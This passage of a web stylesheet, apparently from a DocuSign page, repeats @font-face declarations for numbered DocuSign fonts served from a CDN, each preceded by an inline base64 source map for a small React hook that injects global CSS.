        /*# sourceMappingURL=data:application/json;charset=utf-8;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIi4uLy4uLy4uLy4uL3NyYy9pbnRlcm5hbC9ob29rcy91c2VHbG9iYWxDc3MuanMiXSwibmFtZXMiOltdLCJtYXBwaW5ncyI6IkFBMEJzQyIsImZpbGUiOiIuLi8uLi8uLi8uLi9zcmMvaW50ZXJuYWwvaG9va3MvdXNlR2xvYmFsQ3NzLmpzIiwic291cmNlc0NvbnRlbnQiOlsiaW1wb3J0IFJlYWN0LCB7IHVzZUVmZmVjdCwgdXNlUmVmIH0gZnJvbSAncmVhY3QnXG5cbmltcG9ydCBSZWFjdERPTSBmcm9tICdyZWFjdC1kb20nXG5pbXBvcnQgeyBHbG9iYWwsIGNzcyB9IGZyb20gJ0BlbW90aW9uL2NvcmUnXG5pbXBvcnQgeyBkb2N1bWVudCB9IGZyb20gJy4uLy4uL3N1cHBvcnQvV2ViQVBJJ1xuXG4vKipcbiAqIEEgY3VzdG9tIFJlYWN0IGhvb2sgdGhhdCBpbnNlcnRzIENTUyBpbnRvIHRoZSBET00sIHVzZWZ1bCBmb3IgYWRkaW5nXG4gKiBDU1MgcmVzZXRzIC8gbm9ybWFsaXphdGlvbiAvIGJhc2Ugc3R5bGVzLlxuICpcbiAqIFdoZW4gdGhlIGNvbXBvbmVudCB1c2luZyB0aGlzIGhvb2sgaXMgdW5tb3VudGVkLCB0aGUgQ1NTIHRoYXQgd2FzIGluc2VydGVkXG4gKiBpcyByZW1vdmVkIGFzIHBhcnQgb2YgaXRzIGNsZWFudXAuXG4gKlxuICogQHBhcmFtIHtzdHJpbmd9IGdsb2JhbENzcyAtIEEgc3RyaW5nIGNvbnRhaW5pbmcgQ1NTIHJ1bGVzIHRvIGJlIGluc2VydGVkIGludG8gdGhlIERPTS5cbiAqIEBwYXJhbSB7Ym9vbGVhbn0gW3VzZVJ1bGVzPXRydWVdIC0gQSBib29sZWFuIHNwZWNpZnlpbmcgd2hldGhlciBvciBub3QgdGhlIHByb3ZpZGVkIHN0eWxlc1xuICogc2hvdWxkIGJlIGluc2VydGVkLiBOT1RFOiBSZWFjdCBob29rcyBjYW5ub3QgYmUgY29uZGl0aW9uYWxseSBleGVjdXRlZCwgc28gdGhpcyBib29sZWFuXG4gKiBpcyBwcm92aWRlZCBhcyBhIG1lYW5zIG9mIGR5bmFtaWNhbGx5IHVwZGF0aW5nIHdoZXRoZXIgb3Igbm90IHRoZSBwcm92aWRlZCBDU1MgcnVsZXNcbiAqIHNob3VsZCBiZSB1c2VkLlxuICovXG5jb25zdCB1c2VHbG9iYWxDc3MgPSAoZ2xvYmFsQ3NzLCB1c2VSdWxlcyA9IHRydWUpID0+IHtcbiAgY29uc3QgR2xvYmFsQ3NzRWxlbWVudCA9IHVzZVJlZihkb2N1bWVudC5jcmVhdGVFbGVtZW50KCdkaXYnKSlcblxuICB1c2VFZmZlY3QoKCkgPT4ge1xuICAgIGNvbnN0IHJlbmRlclRhcmdldCA9IEdsb2JhbENzc0VsZW1lbnQuY3VycmVudFxuXG4gICAgaWYgKHVzZVJ1bGVzKSB7XG4gICAgICBSZWFjdERPTS5yZW5kZXIoPEdsb2JhbCBzdHlsZXM9e2NzcyhnbG9iYWxDc3MpfSAvPiwgcmVuZGVyVGFyZ2V0KVxuXG4gICAgICByZXR1cm4gKCkgPT4gUmVhY3RET00udW5tb3VudENvbXBvbmVudEF0Tm9kZShyZW5kZXJUYXJnZXQpXG4gICAgfVxuXG4gICAgcmV0dXJuICgpID0+IHt9XG4gIH0sIFtnbG9iYWxDc3MsIHVzZVJ1bGVzXSlcbn1cblxuZXhwb3J0IGRlZmF1bHQgdXNlR2xvYmFsQ3NzXG4iXX0= */


        @font-face {
            font-family: "2_Docusign";
            font-style: normal;
            font-weight: normal;
            src: url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/2_Docusign.eot?#iefix") format("embedded-opentype"),
                url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/2_Docusign.woff") format("woff"),
                url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/2_Docusign.ttf") format("truetype"),
                url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/2_Docusign.svg#2_Docusign") format("svg");
        }

        /*# sourceMappingURL=data:application/json;charset=utf-8;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIi4uLy4uLy4uLy4uL3NyYy9pbnRlcm5hbC9ob29rcy91c2VHbG9iYWxDc3MuanMiXSwibmFtZXMiOltdLCJtYXBwaW5ncyI6IkFBMEJzQyIsImZpbGUiOiIuLi8uLi8uLi8uLi9zcmMvaW50ZXJuYWwvaG9va3MvdXNlR2xvYmFsQ3NzLmpzIiwic291cmNlc0NvbnRlbnQiOlsiaW1wb3J0IFJlYWN0LCB7IHVzZUVmZmVjdCwgdXNlUmVmIH0gZnJvbSAncmVhY3QnXG5cbmltcG9ydCBSZWFjdERPTSBmcm9tICdyZWFjdC1kb20nXG5pbXBvcnQgeyBHbG9iYWwsIGNzcyB9IGZyb20gJ0BlbW90aW9uL2NvcmUnXG5pbXBvcnQgeyBkb2N1bWVudCB9IGZyb20gJy4uLy4uL3N1cHBvcnQvV2ViQVBJJ1xuXG4vKipcbiAqIEEgY3VzdG9tIFJlYWN0IGhvb2sgdGhhdCBpbnNlcnRzIENTUyBpbnRvIHRoZSBET00sIHVzZWZ1bCBmb3IgYWRkaW5nXG4gKiBDU1MgcmVzZXRzIC8gbm9ybWFsaXphdGlvbiAvIGJhc2Ugc3R5bGVzLlxuICpcbiAqIFdoZW4gdGhlIGNvbXBvbmVudCB1c2luZyB0aGlzIGhvb2sgaXMgdW5tb3VudGVkLCB0aGUgQ1NTIHRoYXQgd2FzIGluc2VydGVkXG4gKiBpcyByZW1vdmVkIGFzIHBhcnQgb2YgaXRzIGNsZWFudXAuXG4gKlxuICogQHBhcmFtIHtzdHJpbmd9IGdsb2JhbENzcyAtIEEgc3RyaW5nIGNvbnRhaW5pbmcgQ1NTIHJ1bGVzIHRvIGJlIGluc2VydGVkIGludG8gdGhlIERPTS5cbiAqIEBwYXJhbSB7Ym9vbGVhbn0gW3VzZVJ1bGVzPXRydWVdIC0gQSBib29sZWFuIHNwZWNpZnlpbmcgd2hldGhlciBvciBub3QgdGhlIHByb3ZpZGVkIHN0eWxlc1xuICogc2hvdWxkIGJlIGluc2VydGVkLiBOT1RFOiBSZWFjdCBob29rcyBjYW5ub3QgYmUgY29uZGl0aW9uYWxseSBleGVjdXRlZCwgc28gdGhpcyBib29sZWFuXG4gKiBpcyBwcm92aWRlZCBhcyBhIG1lYW5zIG9mIGR5bmFtaWNhbGx5IHVwZGF0aW5nIHdoZXRoZXIgb3Igbm90IHRoZSBwcm92aWRlZCBDU1MgcnVsZXNcbiAqIHNob3VsZCBiZSB1c2VkLlxuICovXG5jb25zdCB1c2VHbG9iYWxDc3MgPSAoZ2xvYmFsQ3NzLCB1c2VSdWxlcyA9IHRydWUpID0+IHtcbiAgY29uc3QgR2xvYmFsQ3NzRWxlbWVudCA9IHVzZVJlZihkb2N1bWVudC5jcmVhdGVFbGVtZW50KCdkaXYnKSlcblxuICB1c2VFZmZlY3QoKCkgPT4ge1xuICAgIGNvbnN0IHJlbmRlclRhcmdldCA9IEdsb2JhbENzc0VsZW1lbnQuY3VycmVudFxuXG4gICAgaWYgKHVzZVJ1bGVzKSB7XG4gICAgICBSZWFjdERPTS5yZW5kZXIoPEdsb2JhbCBzdHlsZXM9e2NzcyhnbG9iYWxDc3MpfSAvPiwgcmVuZGVyVGFyZ2V0KVxuXG4gICAgICByZXR1cm4gKCkgPT4gUmVhY3RET00udW5tb3VudENvbXBvbmVudEF0Tm9kZShyZW5kZXJUYXJnZXQpXG4gICAgfVxuXG4gICAgcmV0dXJuICgpID0+IHt9XG4gIH0sIFtnbG9iYWxDc3MsIHVzZVJ1bGVzXSlcbn1cblxuZXhwb3J0IGRlZmF1bHQgdXNlR2xvYmFsQ3NzXG4iXX0= */


        @font-face {
            font-family: "3_Docusign";
            font-style: normal;
            font-weight: normal;
            src: url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/3_Docusign.eot?#iefix") format("embedded-opentype"),
                url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/3_Docusign.woff") format("woff"),
                url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/3_Docusign.ttf") format("truetype"),
                url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/3_Docusign.svg#3_Docusign") format("svg");
        }

        /*# sourceMappingURL=data:application/json;charset=utf-8;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIi4uLy4uLy4uLy4uL3NyYy9pbnRlcm5hbC9ob29rcy91c2VHbG9iYWxDc3MuanMiXSwibmFtZXMiOltdLCJtYXBwaW5ncyI6IkFBMEJzQyIsImZpbGUiOiIuLi8uLi8uLi8uLi9zcmMvaW50ZXJuYWwvaG9va3MvdXNlR2xvYmFsQ3NzLmpzIiwic291cmNlc0NvbnRlbnQiOlsiaW1wb3J0IFJlYWN0LCB7IHVzZUVmZmVjdCwgdXNlUmVmIH0gZnJvbSAncmVhY3QnXG5cbmltcG9ydCBSZWFjdERPTSBmcm9tICdyZWFjdC1kb20nXG5pbXBvcnQgeyBHbG9iYWwsIGNzcyB9IGZyb20gJ0BlbW90aW9uL2NvcmUnXG5pbXBvcnQgeyBkb2N1bWVudCB9IGZyb20gJy4uLy4uL3N1cHBvcnQvV2ViQVBJJ1xuXG4vKipcbiAqIEEgY3VzdG9tIFJlYWN0IGhvb2sgdGhhdCBpbnNlcnRzIENTUyBpbnRvIHRoZSBET00sIHVzZWZ1bCBmb3IgYWRkaW5nXG4gKiBDU1MgcmVzZXRzIC8gbm9ybWFsaXphdGlvbiAvIGJhc2Ugc3R5bGVzLlxuICpcbiAqIFdoZW4gdGhlIGNvbXBvbmVudCB1c2luZyB0aGlzIGhvb2sgaXMgdW5tb3VudGVkLCB0aGUgQ1NTIHRoYXQgd2FzIGluc2VydGVkXG4gKiBpcyByZW1vdmVkIGFzIHBhcnQgb2YgaXRzIGNsZWFudXAuXG4gKlxuICogQHBhcmFtIHtzdHJpbmd9IGdsb2JhbENzcyAtIEEgc3RyaW5nIGNvbnRhaW5pbmcgQ1NTIHJ1bGVzIHRvIGJlIGluc2VydGVkIGludG8gdGhlIERPTS5cbiAqIEBwYXJhbSB7Ym9vbGVhbn0gW3VzZVJ1bGVzPXRydWVdIC0gQSBib29sZWFuIHNwZWNpZnlpbmcgd2hldGhlciBvciBub3QgdGhlIHByb3ZpZGVkIHN0eWxlc1xuICogc2hvdWxkIGJlIGluc2VydGVkLiBOT1RFOiBSZWFjdCBob29rcyBjYW5ub3QgYmUgY29uZGl0aW9uYWxseSBleGVjdXRlZCwgc28gdGhpcyBib29sZWFuXG4gKiBpcyBwcm92aWRlZCBhcyBhIG1lYW5zIG9mIGR5bmFtaWNhbGx5IHVwZGF0aW5nIHdoZXRoZXIgb3Igbm90IHRoZSBwcm92aWRlZCBDU1MgcnVsZXNcbiAqIHNob3VsZCBiZSB1c2VkLlxuICovXG5jb25zdCB1c2VHbG9iYWxDc3MgPSAoZ2xvYmFsQ3NzLCB1c2VSdWxlcyA9IHRydWUpID0+IHtcbiAgY29uc3QgR2xvYmFsQ3NzRWxlbWVudCA9IHVzZVJlZihkb2N1bWVudC5jcmVhdGVFbGVtZW50KCdkaXYnKSlcblxuICB1c2VFZmZlY3QoKCkgPT4ge1xuICAgIGNvbnN0IHJlbmRlclRhcmdldCA9IEdsb2JhbENzc0VsZW1lbnQuY3VycmVudFxuXG4gICAgaWYgKHVzZVJ1bGVzKSB7XG4gICAgICBSZWFjdERPTS5yZW5kZXIoPEdsb2JhbCBzdHlsZXM9e2NzcyhnbG9iYWxDc3MpfSAvPiwgcmVuZGVyVGFyZ2V0KVxuXG4gICAgICByZXR1cm4gKCkgPT4gUmVhY3RET00udW5tb3VudENvbXBvbmVudEF0Tm9kZShyZW5kZXJUYXJnZXQpXG4gICAgfVxuXG4gICAgcmV0dXJuICgpID0+IHt9XG4gIH0sIFtnbG9iYWxDc3MsIHVzZVJ1bGVzXSlcbn1cblxuZXhwb3J0IGRlZmF1bHQgdXNlR2xvYmFsQ3NzXG4iXX0= */


        @font-face {
            font-family: "4_Docusign";
            font-style: normal;
            font-weight: normal;
            src: url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/4_Docusign.eot?#iefix") format("embedded-opentype"),
                url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/4_Docusign.woff") format("woff"),
                url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/4_Docusign.ttf") format("truetype"),
                url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/4_Docusign.svg#4_Docusign") format("svg");
        }

        /*# sourceMappingURL=data:application/json;charset=utf-8;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIi4uLy4uLy4uLy4uL3NyYy9pbnRlcm5hbC9ob29rcy91c2VHbG9iYWxDc3MuanMiXSwibmFtZXMiOltdLCJtYXBwaW5ncyI6IkFBMEJzQyIsImZpbGUiOiIuLi8uLi8uLi8uLi9zcmMvaW50ZXJuYWwvaG9va3MvdXNlR2xvYmFsQ3NzLmpzIiwic291cmNlc0NvbnRlbnQiOlsiaW1wb3J0IFJlYWN0LCB7IHVzZUVmZmVjdCwgdXNlUmVmIH0gZnJvbSAncmVhY3QnXG5cbmltcG9ydCBSZWFjdERPTSBmcm9tICdyZWFjdC1kb20nXG5pbXBvcnQgeyBHbG9iYWwsIGNzcyB9IGZyb20gJ0BlbW90aW9uL2NvcmUnXG5pbXBvcnQgeyBkb2N1bWVudCB9IGZyb20gJy4uLy4uL3N1cHBvcnQvV2ViQVBJJ1xuXG4vKipcbiAqIEEgY3VzdG9tIFJlYWN0IGhvb2sgdGhhdCBpbnNlcnRzIENTUyBpbnRvIHRoZSBET00sIHVzZWZ1bCBmb3IgYWRkaW5nXG4gKiBDU1MgcmVzZXRzIC8gbm9ybWFsaXphdGlvbiAvIGJhc2Ugc3R5bGVzLlxuICpcbiAqIFdoZW4gdGhlIGNvbXBvbmVudCB1c2luZyB0aGlzIGhvb2sgaXMgdW5tb3VudGVkLCB0aGUgQ1NTIHRoYXQgd2FzIGluc2VydGVkXG4gKiBpcyByZW1vdmVkIGFzIHBhcnQgb2YgaXRzIGNsZWFudXAuXG4gKlxuICogQHBhcmFtIHtzdHJpbmd9IGdsb2JhbENzcyAtIEEgc3RyaW5nIGNvbnRhaW5pbmcgQ1NTIHJ1bGVzIHRvIGJlIGluc2VydGVkIGludG8gdGhlIERPTS5cbiAqIEBwYXJhbSB7Ym9vbGVhbn0gW3VzZVJ1bGVzPXRydWVdIC0gQSBib29sZWFuIHNwZWNpZnlpbmcgd2hldGhlciBvciBub3QgdGhlIHByb3ZpZGVkIHN0eWxlc1xuICogc2hvdWxkIGJlIGluc2VydGVkLiBOT1RFOiBSZWFjdCBob29rcyBjYW5ub3QgYmUgY29uZGl0aW9uYWxseSBleGVjdXRlZCwgc28gdGhpcyBib29sZWFuXG4gKiBpcyBwcm92aWRlZCBhcyBhIG1lYW5zIG9mIGR5bmFtaWNhbGx5IHVwZGF0aW5nIHdoZXRoZXIgb3Igbm90IHRoZSBwcm92aWRlZCBDU1MgcnVsZXNcbiAqIHNob3VsZCBiZSB1c2VkLlxuICovXG5jb25zdCB1c2VHbG9iYWxDc3MgPSAoZ2xvYmFsQ3NzLCB1c2VSdWxlcyA9IHRydWUpID0+IHtcbiAgY29uc3QgR2xvYmFsQ3NzRWxlbWVudCA9IHVzZVJlZihkb2N1bWVudC5jcmVhdGVFbGVtZW50KCdkaXYnKSlcblxuICB1c2VFZmZlY3QoKCkgPT4ge1xuICAgIGNvbnN0IHJlbmRlclRhcmdldCA9IEdsb2JhbENzc0VsZW1lbnQuY3VycmVudFxuXG4gICAgaWYgKHVzZVJ1bGVzKSB7XG4gICAgICBSZWFjdERPTS5yZW5kZXIoPEdsb2JhbCBzdHlsZXM9e2NzcyhnbG9iYWxDc3MpfSAvPiwgcmVuZGVyVGFyZ2V0KVxuXG4gICAgICByZXR1cm4gKCkgPT4gUmVhY3RET00udW5tb3VudENvbXBvbmVudEF0Tm9kZShyZW5kZXJUYXJnZXQpXG4gICAgfVxuXG4gICAgcmV0dXJuICgpID0+IHt9XG4gIH0sIFtnbG9iYWxDc3MsIHVzZVJ1bGVzXSlcbn1cblxuZXhwb3J0IGRlZmF1bHQgdXNlR2xvYmFsQ3NzXG4iXX0= */


        @font-face {
            font-family: "5_Docusign";
            font-style: normal;
            font-weight: normal;
            src: url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/5_Docusign.eot?#iefix") format("embedded-opentype"),
                url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/5_Docusign.woff") format("woff"),
                url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/5_Docusign.ttf") format("truetype"),
                url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/5_Docusign.svg#5_Docusign") format("svg");
        }

        /*# sourceMappingURL=data:application/json;charset=utf-8;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIi4uLy4uLy4uLy4uL3NyYy9pbnRlcm5hbC9ob29rcy91c2VHbG9iYWxDc3MuanMiXSwibmFtZXMiOltdLCJtYXBwaW5ncyI6IkFBMEJzQyIsImZpbGUiOiIuLi8uLi8uLi8uLi9zcmMvaW50ZXJuYWwvaG9va3MvdXNlR2xvYmFsQ3NzLmpzIiwic291cmNlc0NvbnRlbnQiOlsiaW1wb3J0IFJlYWN0LCB7IHVzZUVmZmVjdCwgdXNlUmVmIH0gZnJvbSAncmVhY3QnXG5cbmltcG9ydCBSZWFjdERPTSBmcm9tICdyZWFjdC1kb20nXG5pbXBvcnQgeyBHbG9iYWwsIGNzcyB9IGZyb20gJ0BlbW90aW9uL2NvcmUnXG5pbXBvcnQgeyBkb2N1bWVudCB9IGZyb20gJy4uLy4uL3N1cHBvcnQvV2ViQVBJJ1xuXG4vKipcbiAqIEEgY3VzdG9tIFJlYWN0IGhvb2sgdGhhdCBpbnNlcnRzIENTUyBpbnRvIHRoZSBET00sIHVzZWZ1bCBmb3IgYWRkaW5nXG4gKiBDU1MgcmVzZXRzIC8gbm9ybWFsaXphdGlvbiAvIGJhc2Ugc3R5bGVzLlxuICpcbiAqIFdoZW4gdGhlIGNvbXBvbmVudCB1c2luZyB0aGlzIGhvb2sgaXMgdW5tb3VudGVkLCB0aGUgQ1NTIHRoYXQgd2FzIGluc2VydGVkXG4gKiBpcyByZW1vdmVkIGFzIHBhcnQgb2YgaXRzIGNsZWFudXAuXG4gKlxuICogQHBhcmFtIHtzdHJpbmd9IGdsb2JhbENzcyAtIEEgc3RyaW5nIGNvbnRhaW5pbmcgQ1NTIHJ1bGVzIHRvIGJlIGluc2VydGVkIGludG8gdGhlIERPTS5cbiAqIEBwYXJhbSB7Ym9vbGVhbn0gW3VzZVJ1bGVzPXRydWVdIC0gQSBib29sZWFuIHNwZWNpZnlpbmcgd2hldGhlciBvciBub3QgdGhlIHByb3ZpZGVkIHN0eWxlc1xuICogc2hvdWxkIGJlIGluc2VydGVkLiBOT1RFOiBSZWFjdCBob29rcyBjYW5ub3QgYmUgY29uZGl0aW9uYWxseSBleGVjdXRlZCwgc28gdGhpcyBib29sZWFuXG4gKiBpcyBwcm92aWRlZCBhcyBhIG1lYW5zIG9mIGR5bmFtaWNhbGx5IHVwZGF0aW5nIHdoZXRoZXIgb3Igbm90IHRoZSBwcm92aWRlZCBDU1MgcnVsZXNcbiAqIHNob3VsZCBiZSB1c2VkLlxuICovXG5jb25zdCB1c2VHbG9iYWxDc3MgPSAoZ2xvYmFsQ3NzLCB1c2VSdWxlcyA9IHRydWUpID0+IHtcbiAgY29uc3QgR2xvYmFsQ3NzRWxlbWVudCA9IHVzZVJlZihkb2N1bWVudC5jcmVhdGVFbGVtZW50KCdkaXYnKSlcblxuICB1c2VFZmZlY3QoKCkgPT4ge1xuICAgIGNvbnN0IHJlbmRlclRhcmdldCA9IEdsb2JhbENzc0VsZW1lbnQuY3VycmVudFxuXG4gICAgaWYgKHVzZVJ1bGVzKSB7XG4gICAgICBSZWFjdERPTS5yZW5kZXIoPEdsb2JhbCBzdHlsZXM9e2NzcyhnbG9iYWxDc3MpfSAvPiwgcmVuZGVyVGFyZ2V0KVxuXG4gICAgICByZXR1cm4gKCkgPT4gUmVhY3RET00udW5tb3VudENvbXBvbmVudEF0Tm9kZShyZW5kZXJUYXJnZXQpXG4gICAgfVxuXG4gICAgcmV0dXJuICgpID0+IHt9XG4gIH0sIFtnbG9iYWxDc3MsIHVzZVJ1bGVzXSlcbn1cblxuZXhwb3J0IGRlZmF1bHQgdXNlR2xvYmFsQ3NzXG4iXX0= */


        @font-face {
            font-family: "6_Docusign";
            font-style: normal;
            font-weight: normal;
            src: url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/6_Docusign.eot?#iefix") format("embedded-opentype"),
                url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/6_Docusign.woff") format("woff"),
                url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/6_Docusign.ttf") format("truetype"),
                url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/6_Docusign.svg#6_Docusign") format("svg");
        }

        /*# sourceMappingURL=data:application/json;charset=utf-8;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIi4uLy4uLy4uLy4uL3NyYy9pbnRlcm5hbC9ob29rcy91c2VHbG9iYWxDc3MuanMiXSwibmFtZXMiOltdLCJtYXBwaW5ncyI6IkFBMEJzQyIsImZpbGUiOiIuLi8uLi8uLi8uLi9zcmMvaW50ZXJuYWwvaG9va3MvdXNlR2xvYmFsQ3NzLmpzIiwic291cmNlc0NvbnRlbnQiOlsiaW1wb3J0IFJlYWN0LCB7IHVzZUVmZmVjdCwgdXNlUmVmIH0gZnJvbSAncmVhY3QnXG5cbmltcG9ydCBSZWFjdERPTSBmcm9tICdyZWFjdC1kb20nXG5pbXBvcnQgeyBHbG9iYWwsIGNzcyB9IGZyb20gJ0BlbW90aW9uL2NvcmUnXG5pbXBvcnQgeyBkb2N1bWVudCB9IGZyb20gJy4uLy4uL3N1cHBvcnQvV2ViQVBJJ1xuXG4vKipcbiAqIEEgY3VzdG9tIFJlYWN0IGhvb2sgdGhhdCBpbnNlcnRzIENTUyBpbnRvIHRoZSBET00sIHVzZWZ1bCBmb3IgYWRkaW5nXG4gKiBDU1MgcmVzZXRzIC8gbm9ybWFsaXphdGlvbiAvIGJhc2Ugc3R5bGVzLlxuICpcbiAqIFdoZW4gdGhlIGNvbXBvbmVudCB1c2luZyB0aGlzIGhvb2sgaXMgdW5tb3VudGVkLCB0aGUgQ1NTIHRoYXQgd2FzIGluc2VydGVkXG4gKiBpcyByZW1vdmVkIGFzIHBhcnQgb2YgaXRzIGNsZWFudXAuXG4gKlxuICogQHBhcmFtIHtzdHJpbmd9IGdsb2JhbENzcyAtIEEgc3RyaW5nIGNvbnRhaW5pbmcgQ1NTIHJ1bGVzIHRvIGJlIGluc2VydGVkIGludG8gdGhlIERPTS5cbiAqIEBwYXJhbSB7Ym9vbGVhbn0gW3VzZVJ1bGVzPXRydWVdIC0gQSBib29sZWFuIHNwZWNpZnlpbmcgd2hldGhlciBvciBub3QgdGhlIHByb3ZpZGVkIHN0eWxlc1xuICogc2hvdWxkIGJlIGluc2VydGVkLiBOT1RFOiBSZWFjdCBob29rcyBjYW5ub3QgYmUgY29uZGl0aW9uYWxseSBleGVjdXRlZCwgc28gdGhpcyBib29sZWFuXG4gKiBpcyBwcm92aWRlZCBhcyBhIG1lYW5zIG9mIGR5bmFtaWNhbGx5IHVwZGF0aW5nIHdoZXRoZXIgb3Igbm90IHRoZSBwcm92aWRlZCBDU1MgcnVsZXNcbiAqIHNob3VsZCBiZSB1c2VkLlxuICovXG5jb25zdCB1c2VHbG9iYWxDc3MgPSAoZ2xvYmFsQ3NzLCB1c2VSdWxlcyA9IHRydWUpID0+IHtcbiAgY29uc3QgR2xvYmFsQ3NzRWxlbWVudCA9IHVzZVJlZihkb2N1bWVudC5jcmVhdGVFbGVtZW50KCdkaXYnKSlcblxuICB1c2VFZmZlY3QoKCkgPT4ge1xuICAgIGNvbnN0IHJlbmRlclRhcmdldCA9IEdsb2JhbENzc0VsZW1lbnQuY3VycmVudFxuXG4gICAgaWYgKHVzZVJ1bGVzKSB7XG4gICAgICBSZWFjdERPTS5yZW5kZXIoPEdsb2JhbCBzdHlsZXM9e2NzcyhnbG9iYWxDc3MpfSAvPiwgcmVuZGVyVGFyZ2V0KVxuXG4gICAgICByZXR1cm4gKCkgPT4gUmVhY3RET00udW5tb3VudENvbXBvbmVudEF0Tm9kZShyZW5kZXJUYXJnZXQpXG4gICAgfVxuXG4gICAgcmV0dXJuICgpID0+IHt9XG4gIH0sIFtnbG9iYWxDc3MsIHVzZVJ1bGVzXSlcbn1cblxuZXhwb3J0IGRlZmF1bHQgdXNlR2xvYmFsQ3NzXG4iXX0= */


        @font-face {
            font-family: "7_Docusign";
            font-style: normal;
            font-weight: normal;
            src: url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/7_Docusign.eot?#iefix") format("embedded-opentype"),
                url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/7_Docusign.woff") format("woff"),
                url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/7_Docusign.ttf") format("truetype"),
                url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/7_Docusign.svg#7_Docusign") format("svg");
        }

        /*# sourceMappingURL=data:application/json;charset=utf-8;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbIi4uLy4uLy4uLy4uL3NyYy9pbnRlcm5hbC9ob29rcy91c2VHbG9iYWxDc3MuanMiXSwibmFtZXMiOltdLCJtYXBwaW5ncyI6IkFBMEJzQyIsImZpbGUiOiIuLi8uLi8uLi8uLi9zcmMvaW50ZXJuYWwvaG9va3MvdXNlR2xvYmFsQ3NzLmpzIiwic291cmNlc0NvbnRlbnQiOlsiaW1wb3J0IFJlYWN0LCB7IHVzZUVmZmVjdCwgdXNlUmVmIH0gZnJvbSAncmVhY3QnXG5cbmltcG9ydCBSZWFjdERPTSBmcm9tICdyZWFjdC1kb20nXG5pbXBvcnQgeyBHbG9iYWwsIGNzcyB9IGZyb20gJ0BlbW90aW9uL2NvcmUnXG5pbXBvcnQgeyBkb2N1bWVudCB9IGZyb20gJy4uLy4uL3N1cHBvcnQvV2ViQVBJJ1xuXG4vKipcbiAqIEEgY3VzdG9tIFJlYWN0IGhvb2sgdGhhdCBpbnNlcnRzIENTUyBpbnRvIHRoZSBET00sIHVzZWZ1bCBmb3IgYWRkaW5nXG4gKiBDU1MgcmVzZXRzIC8gbm9ybWFsaXphdGlvbiAvIGJhc2Ugc3R5bGVzLlxuICpcbiAqIFdoZW4gdGhlIGNvbXBvbmVudCB1c2luZyB0aGlzIGhvb2sgaXMgdW5tb3VudGVkLCB0aGUgQ1NTIHRoYXQgd2FzIGluc2VydGVkXG4gKiBpcyByZW1vdmVkIGFzIHBhcnQgb2YgaXRzIGNsZWFudXAuXG4gKlxuICogQHBhcmFtIHtzdHJpbmd9IGdsb2JhbENzcyAtIEEgc3RyaW5nIGNvbnRhaW5pbmcgQ1NTIHJ1bGVzIHRvIGJlIGluc2VydGVkIGludG8gdGhlIERPTS5cbiAqIEBwYXJhbSB7Ym9vbGVhbn0gW3VzZVJ1bGVzPXRydWVdIC0gQSBib29sZWFuIHNwZWNpZnlpbmcgd2hldGhlciBvciBub3QgdGhlIHByb3ZpZGVkIHN0eWxlc1xuICogc2hvdWxkIGJlIGluc2VydGVkLiBOT1RFOiBSZWFjdCBob29rcyBjYW5ub3QgYmUgY29uZGl0aW9uYWxseSBleGVjdXRlZCwgc28gdGhpcyBib29sZWFuXG4gKiBpcyBwcm92aWRlZCBhcyBhIG1lYW5zIG9mIGR5bmFtaWNhbGx5IHVwZGF0aW5nIHdoZXRoZXIgb3Igbm90IHRoZSBwcm92aWRlZCBDU1MgcnVsZXNcbiAqIHNob3VsZCBiZSB1c2VkLlxuICovXG5jb25zdCB1c2VHbG9iYWxDc3MgPSAoZ2xvYmFsQ3NzLCB1c2VSdWxlcyA9IHRydWUpID0+IHtcbiAgY29uc3QgR2xvYmFsQ3NzRWxlbWVudCA9IHVzZVJlZihkb2N1bWVudC5jcmVhdGVFbGVtZW50KCdkaXYnKSlcblxuICB1c2VFZmZlY3QoKCkgPT4ge1xuICAgIGNvbnN0IHJlbmRlclRhcmdldCA9IEdsb2JhbENzc0VsZW1lbnQuY3VycmVudFxuXG4gICAgaWYgKHVzZVJ1bGVzKSB7XG4gICAgICBSZWFjdERPTS5yZW5kZXIoPEdsb2JhbCBzdHlsZXM9e2NzcyhnbG9iYWxDc3MpfSAvPiwgcmVuZGVyVGFyZ2V0KVxuXG4gICAgICByZXR1cm4gKCkgPT4gUmVhY3RET00udW5tb3VudENvbXBvbmVudEF0Tm9kZShyZW5kZXJUYXJnZXQpXG4gICAgfVxuXG4gICAgcmV0dXJuICgpID0+IHt9XG4gIH0sIFtnbG9iYWxDc3MsIHVzZVJ1bGVzXSlcbn1cblxuZXhwb3J0IGRlZmF1bHQgdXNlR2xvYmFsQ3NzXG4iXX0= */


        @font-face {
            font-family: "8_Docusign";
            font-style: normal;
            font-weight: normal;
            src: url("https://docucdn-a.akamaihd.net/olive/fonts/2.8.0/8_Docusign.eot?#iefix") format("embedded-opentype"),
